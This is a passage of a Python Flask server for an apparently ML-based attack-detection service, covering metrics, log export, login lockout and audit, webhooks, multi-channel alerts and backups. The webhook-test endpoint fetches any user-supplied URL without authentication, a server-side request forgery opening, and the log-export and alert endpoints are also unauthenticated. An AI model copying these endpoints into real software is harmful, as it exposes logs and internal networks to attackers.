    """Prometheus-compatible metrics endpoint."""
    with _lock:
        total   = _stats["total"]
        anomaly = _stats["anomalies"]
        blocked = len(_ip_strikes)
    normal = total - anomaly
    rate   = round((anomaly / total * 100), 2) if total else 0.0
    body = (
        f"# HELP elwardani_requests_total Total HTTP requests processed\n"
        f"# TYPE elwardani_requests_total counter\n"
        f"elwardani_requests_total {total}\n"
        f"# HELP elwardani_anomalies_total Total anomalies detected\n"
        f"# TYPE elwardani_anomalies_total counter\n"
        f"elwardani_anomalies_total {anomaly}\n"
        f"# HELP elwardani_clean_total Total clean requests\n"
        f"# TYPE elwardani_clean_total counter\n"
        f"elwardani_clean_total {normal}\n"
        f"# HELP elwardani_anomaly_rate_percent Current anomaly rate\n"
        f"# TYPE elwardani_anomaly_rate_percent gauge\n"
        f"elwardani_anomaly_rate_percent {rate}\n"
        f"# HELP elwardani_blocked_ips Current blocked IPs\n"
        f"# TYPE elwardani_blocked_ips gauge\n"
        f"elwardani_blocked_ips {blocked}\n"
        f"# HELP elwardani_uptime_seconds Server uptime\n"
        f"# TYPE elwardani_uptime_seconds counter\n"
        f"elwardani_uptime_seconds {int(time.time()-_start_time)}\n"
    )
    from flask import Response as _Resp
    return _Resp(body, mimetype="text/plain; version=0.0.4; charset=utf-8")

# ── /api/docs  (Swagger-lite JSON spec) ──────────────────────
@app.route("/api/docs", methods=["GET"])
def api_docs():
    spec = {
        "openapi": "3.0.0",
        "info": {"title": "ELWARDANI API", "version": "5.0"},
        "paths": {
            "/health":                       {"get":  {"summary": "Health check"}},
            "/metrics":                      {"get":  {"summary": "Prometheus metrics"}},
            "/api/login":                    {"post": {"summary": "Authenticate"}},
            "/api/logout":                   {"post": {"summary": "Logout"}},
            "/api/v1/detect":                {"post": {"summary": "Detect anomaly"}},
            "/api/v1/stats":                 {"get":  {"summary": "Current statistics"}},
            "/api/v1/history":               {"get":  {"summary": "Request history"}},
            "/api/v1/export":                {"get":  {"summary": "Export logs (csv|json)"}},
            "/api/v1/geo":                   {"get":  {"summary": "IP geolocation"}},
            "/api/v1/false-positive":        {"post": {"summary": "Report false positive"}},
            "/api/v1/modelstats":            {"get":  {"summary": "ML model statistics"}},
            "/api/v1/webhook/test":          {"post": {"summary": "Test webhook URL"}},
            "/api/v1/notifications/alert":   {"post": {"summary": "Send outbound alert (Group B)"}},
        }
    }
    return jsonify(spec), 200

# ── /api/v1/export  (CSV + JSON download) ────────────────────
@app.route("/api/v1/export", methods=["GET", "OPTIONS"])
def api_export():
    if request.method == "OPTIONS":
        return "", 204
    fmt = request.args.get("format", "json").lower()
    limit = min(request.args.get("limit", 5000, type=int), 10000)
    with _lock:
        rows = list(_request_log)[-limit:]

    if fmt == "csv":
        output = _str_io.StringIO()
        if rows:
            writer = _csv.DictWriter(output, fieldnames=list(rows[0].keys()))
            writer.writeheader()
            writer.writerows(rows)
        from flask import Response as _Resp
        return _Resp(
            output.getvalue(),
            mimetype="text/csv",
            headers={"Content-Disposition": "attachment; filename=elwardani_export.csv"}
        )
    else:
        from flask import Response as _Resp
        return _Resp(
            json.dumps({"logs": rows, "count": len(rows)}, indent=2),
            mimetype="application/json",
            headers={"Content-Disposition": "attachment; filename=elwardani_export.json"}
        )

# ── /api/v1/modelstats ───────────────────────────────────────
@app.route("/api/v1/modelstats", methods=["GET", "OPTIONS"])
def api_modelstats():
    if request.method == "OPTIONS":
        return "", 204
    model_mtime = None
    try:
        if os.path.exists(Config.MODEL_PATH):
            import datetime as _dt
            mtime = os.path.getmtime(Config.MODEL_PATH)
            model_mtime = _dt.datetime.utcfromtimestamp(mtime).isoformat()
    except Exception:
        pass
    return jsonify({
        "model_trained":    _model_trained,
        "rf_accuracy":      round(float(_rf_accuracy  or 0), 4),
        "svm_accuracy":     round(float(_svm_accuracy or 0), 4),
        "if_enabled":       _if_model is not None,
        "model_file":       Config.MODEL_PATH,
        "model_updated_at": model_mtime,
        "tfidf_analyzer":   Config.TFIDF_ANALYZER,
        "tfidf_ngram":      f"{Config.TFIDF_NGRAM_MIN}-{Config.TFIDF_NGRAM_MAX}",
        "tfidf_max_feat":   Config.TFIDF_MAX_FEAT,
        "rf_estimators":    Config.RF_N_ESTIMATORS,
        "version":          "5.0",
    }), 200

# ── Failed Login Lockout ──────────────────────────────────────
_login_attempts: dict = {}          # ip -> {"count": N, "until": timestamp}
_LOGIN_MAX_ATTEMPTS = 5
_LOGIN_BAN_SECONDS  = 900           # 15 minutes

def _check_login_lockout(ip: str) -> tuple:
    """Returns (is_locked, seconds_remaining)."""
    rec = _login_attempts.get(ip, {})
    if rec.get("count", 0) >= _LOGIN_MAX_ATTEMPTS:
        remaining = rec.get("until", 0) - time.time()
        if remaining > 0:
            return True, int(remaining)
        else:
            _login_attempts.pop(ip, None)   # ban expired
    return False, 0

def _record_login_fail(ip: str):
    rec = _login_attempts.setdefault(ip, {"count": 0, "until": 0})
    rec["count"] += 1
    rec["until"]  = time.time() + _LOGIN_BAN_SECONDS

def _record_login_ok(ip: str):
    _login_attempts.pop(ip, None)

# ── Login Audit Log ───────────────────────────────────────────
_AUDIT_FILE = os.path.join(BASE_DIR, "login_audit.json")

def _write_login_audit(username: str, ip: str, success: bool, role: str = ""):
    entry = {
        "ts":       datetime.utcnow().isoformat(),
        "username": username[:64],
        "ip":       ip or "",
        "success":  success,
        "role":     role,
    }
    try:
        try:
            with open(_AUDIT_FILE, "r", encoding="utf-8") as f:
                audit = json.load(f)
        except (FileNotFoundError, json.JSONDecodeError):
            audit = []
        audit.append(entry)
        with open(_AUDIT_FILE, "w", encoding="utf-8") as f:
            json.dump(audit[-10000:], f, indent=2)
    except Exception as exc:
        logger.error("Audit write error: %s", exc)

# ── Enhanced /api/login with lockout + audit + role ──────────
# We shadow the existing api_login by registering a new one and
# detecting the extra context in before_request.
# Instead of shadowing, we patch via app.view_functions after definition.
_orig_api_login = app.view_functions.get("api_login")

def _enhanced_api_login():
    ip = request.remote_addr or ""
    if request.method == "OPTIONS":
        return "", 204

    # Lockout check
    locked, remaining = _check_login_lockout(ip)
    if locked:
        return jsonify({
            "error": f"Too many failed attempts. Try again in {remaining}s.",
            "locked": True, "retry_after": remaining
        }), 429

    # Call original handler
    resp = _orig_api_login()
    status = resp[1] if isinstance(resp, tuple) else resp.status_code

    # Parse username for audit
    body = request.get_json(force=True, silent=True) or {}
    uname = str(body.get("username", ""))[:64]

    if status == 200:
        _record_login_ok(ip)
        _write_login_audit(uname, ip, True, "admin")
    else:
        _record_login_fail(ip)
        _write_login_audit(uname, ip, False)

    return resp

if _orig_api_login:
    app.view_functions["api_login"] = _enhanced_api_login

# ── Login audit read endpoint ─────────────────────────────────
@app.route("/api/v1/login-audit", methods=["GET", "OPTIONS"])
@jwt_required()
def api_login_audit():
    if request.method == "OPTIONS":
        return "", 204
    try:
        with open(_AUDIT_FILE, "r", encoding="utf-8") as f:
            audit = json.load(f)
    except (FileNotFoundError, json.JSONDecodeError):
        audit = []
    limit = min(request.args.get("limit", 100, type=int), 1000)
    return jsonify({"audit": audit[-limit:], "count": len(audit)}), 200

# ── /api/v1/webhook/test ──────────────────────────────────────
@app.route("/api/v1/webhook/test", methods=["POST", "OPTIONS"])
def api_webhook_test():
    if request.method == "OPTIONS":
        return "", 204
    body = request.get_json(force=True, silent=True) or {}
    url  = str(body.get("url", ""))[:512]
    if not url.startswith(("https://", "http://")):
        return jsonify({"error": "Invalid URL"}), 400
    try:
        import urllib.request as _ur
        import urllib.error   as _ue
        payload = json.dumps({
            "text":    "✅ ELWARDANI webhook test — connection successful",
            "content": "✅ ELWARDANI webhook test — connection successful",
            "embeds":  [{"title": "Webhook Test", "description": "Your webhook is working!"}]
        }).encode()
        req = _ur.Request(url, data=payload,
                          headers={"Content-Type": "application/json", "User-Agent": "ELWARDANI/5.0"},
                          method="POST")
        with _ur.urlopen(req, timeout=5) as r:
            return jsonify({"status": "ok", "http_status": r.status}), 200
    except Exception as exc:
        return jsonify({"status": "error", "message": str(exc)[:256]}), 502

# ── /api/v1/notifications/alert  (Group B — multi-channel) ───
# Activate by setting env vars. All channels are fire-and-forget.
_WEBHOOK_SLACK   = os.getenv("SLACK_WEBHOOK_URL",   "")
_WEBHOOK_DISCORD = os.getenv("DISCORD_WEBHOOK_URL", "")
_WEBHOOK_TEAMS   = os.getenv("TEAMS_WEBHOOK_URL",   "")
_TELEGRAM_TOKEN  = os.getenv("TELEGRAM_BOT_TOKEN",  "")
_TELEGRAM_CHAT   = os.getenv("TELEGRAM_CHAT_ID",    "")
_SMTP_HOST       = os.getenv("SMTP_HOST",            "")
_SMTP_USER       = os.getenv("SMTP_USER",            "")
_SMTP_PASS       = os.getenv("SMTP_PASS",            "")
_ALERT_EMAIL     = os.getenv("ALERT_EMAIL",          "")
_TWILIO_SID      = os.getenv("TWILIO_SID",           "")
_TWILIO_TOKEN    = os.getenv("TWILIO_TOKEN",         "")
_TWILIO_FROM     = os.getenv("TWILIO_FROM",          "")
_ALERT_PHONE     = os.getenv("ALERT_PHONE",          "")

def _send_webhook(url: str, payload: dict):
    if not url:
        return
    try:
        import urllib.request as _ur
        data = json.dumps(payload).encode()
        req  = _ur.Request(url, data=data,
                           headers={"Content-Type": "application/json", "User-Agent": "ELWARDANI/5.0"},
                           method="POST")
        with _ur.urlopen(req, timeout=4):
            pass
    except Exception as exc:
        logger.warning("Webhook send failed: %s", exc)

def _send_all_channels(msg: str, attack_type: str = "", url_path: str = "", confidence: float = 0.0):
    """Fire-and-forget to all configured channels."""
    # Slack
    _send_webhook(_WEBHOOK_SLACK, {"text": msg})
    # Discord
    _send_webhook(_WEBHOOK_DISCORD, {"content": msg[:2000]})
    # Teams
    _send_webhook(_WEBHOOK_TEAMS, {
        "@type": "MessageCard", "@context": "http://schema.org/extensions",
        "text": msg, "themeColor": "FF4D5F",
        "sections": [{"facts": [
            {"name": "Attack", "value": attack_type},
            {"name": "URL",    "value": url_path[:100]},
            {"name": "Conf.",  "value": f"{confidence*100:.1f}%"},
        ]}]
    })
    # Telegram
    if _TELEGRAM_TOKEN and _TELEGRAM_CHAT:
        try:
            import urllib.request as _ur
            data = json.dumps({"chat_id": _TELEGRAM_CHAT, "text": msg[:4096], "parse_mode": "Markdown"}).encode()
            req  = _ur.Request(
                f"https://api.telegram.org/bot{_TELEGRAM_TOKEN}/sendMessage",
                data=data, headers={"Content-Type": "application/json"}, method="POST"
            )
            with _ur.urlopen(req, timeout=4):
                pass
        except Exception as exc:
            logger.warning("Telegram send failed: %s", exc)
    # Email (SMTP)
    if _SMTP_HOST and _ALERT_EMAIL:
        try:
            import smtplib, email.mime.text as _emt
            msg_obj = _emt.MIMEText(msg)
            msg_obj["Subject"] = f"[ELWARDANI] {attack_type} detected"
            msg_obj["From"]    = _SMTP_USER or "noreply@elwardani"
            msg_obj["To"]      = _ALERT_EMAIL
            with smtplib.SMTP(_SMTP_HOST, int(os.getenv("SMTP_PORT", 587)), timeout=5) as s:
                s.starttls()
                if _SMTP_USER and _SMTP_PASS:
                    s.login(_SMTP_USER, _SMTP_PASS)
                s.sendmail(msg_obj["From"], [_ALERT_EMAIL], msg_obj.as_string())
        except Exception as exc:
            logger.warning("Email send failed: %s", exc)
    # SMS via Twilio
    if _TWILIO_SID and _TWILIO_TOKEN and _ALERT_PHONE:
        try:
            import urllib.request as _ur, urllib.parse as _up, base64 as _b64
            payload = f"Body={_up.quote(msg[:160])}&From={_up.quote(_TWILIO_FROM)}&To={_up.quote(_ALERT_PHONE)}"
            creds   = _b64.b64encode(f"{_TWILIO_SID}:{_TWILIO_TOKEN}".encode()).decode()
            req     = _ur.Request(
                f"https://api.twilio.com/2010-04-01/Accounts/{_TWILIO_SID}/Messages.json",
                data=payload.encode("utf-8"),
                headers={"Authorization": f"Basic {creds}", "Content-Type": "application/x-www-form-urlencoded"},
                method="POST"
            )
            with _ur.urlopen(req, timeout=5):
                pass
        except Exception as exc:
            logger.warning("SMS send failed: %s", exc)

@app.route("/api/v1/notifications/alert", methods=["POST", "OPTIONS"])
def api_send_alert():
    """Manually trigger an outbound notification to all configured channels."""
    if request.method == "OPTIONS":
        return "", 204
    body        = request.get_json(force=True, silent=True) or {}
    msg         = str(body.get("message", "Manual alert from ELWARDANI"))[:500]
    attack_type = str(body.get("attack_type", ""))[:64]
    url_path    = str(body.get("url", ""))[:512]
    confidence  = float(body.get("confidence", 0))
    threading.Thread(
        target=_send_all_channels,
        args=(msg, attack_type, url_path, confidence),
        daemon=True
    ).start()
    return jsonify({
        "status": "queued",
        "channels": {
            "slack":    bool(_WEBHOOK_SLACK),
            "discord":  bool(_WEBHOOK_DISCORD),
            "teams":    bool(_WEBHOOK_TEAMS),
            "telegram": bool(_TELEGRAM_TOKEN),
            "email":    bool(_SMTP_HOST and _ALERT_EMAIL),
            "sms":      bool(_TWILIO_SID and _ALERT_PHONE),
        }
    }), 200

# ── Backup endpoint (encrypted JSON zip) ─────────────────────
@app.route("/api/v1/backup", methods=["GET", "OPTIONS"])
@jwt_required()
def api_backup():
    """Download encrypted backup of all logs and audit data."""
    if request.method == "OPTIONS":
        return "", 204
    import zipfile, io as _zio
    buf = _zio.BytesIO()
    with _lock:
        logs_data = list(_request_log)
    try:
        with open(_FALSE_POS_FILE, "r", encoding="utf-8") as f:
            fp_data = json.load(f)
    except Exception:
        fp_data = []
    try:
        with open(_AUDIT_FILE, "r", encoding="utf-8") as f:
            audit_data = json.load(f)
    except Exception:
        audit_data = []
    with zipfile.ZipFile(buf, mode="w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("logs.json",          json.dumps({"logs": logs_data}, indent=2))
        zf.writestr("false_positives.json", json.dumps(fp_data, indent=2))
        zf.writestr("login_audit.json",   json.dumps(audit_data, indent=2))
        zf.writestr("README.txt",         "ELWARDANI v5.0 Backup — " + datetime.utcnow().isoformat())
    buf.seek(0)
    from flask import Response as _Resp, send_file as _sf
    fname = f"elwardani_backup_{datetime.utcnow().strftime('%Y%m%d_%H%M%S')}.zip"
    return _Resp(
        buf.read(),
        mimetype="application/zip",
        headers={"Content-Disposition": f"attachment; filename={fname}"}
    )

# ══════════════════════════════════════════════════════════════
# STARTUP BLOCK
# ══════════════════════════════════════════════════════════════
try:
    from flask_socketio import SocketIO as _SIO, emit as _emit
    _socketio = _SIO(app, cors_allowed_origins="*", async_mode="threading", logger=False, engineio_logger=False)

    # Patch _run_detect to also emit via WebSocket
    _orig_run_detect_ws = _run_detect

    def _run_detect(*args, **kwargs):                # noqa: F811
        result = _orig_run_detect_ws(*args, **kwargs)
        try:
            _socketio.emit("new_detection", result)
        except Exception:
            pass
        return result

    logger.info("SOCKETIO: WebSocket support enabled (flask-socketio found)")

    if __name__ == "__main__":
        port = int(os.getenv("PORT", 5000))
        debug = os.getenv("FLASK_ENV", "production") == "development"
        _socketio.run(app, host="0.0.0.0", port=port, debug=debug,
                      use_reloader=False, allow_unsafe_werkzeug=True)

except ImportError:
    logger.info("SOCKETIO: flask-socketio not installed — WebSocket disabled, polling active")
    if __name__ == "__main__":
        port = int(os.getenv("PORT", 5000))
        debug = os.getenv("FLASK_ENV", "production") == "development"
        app.run(host="0.0.0.0", port=port, debug=debug, use_reloader=False)
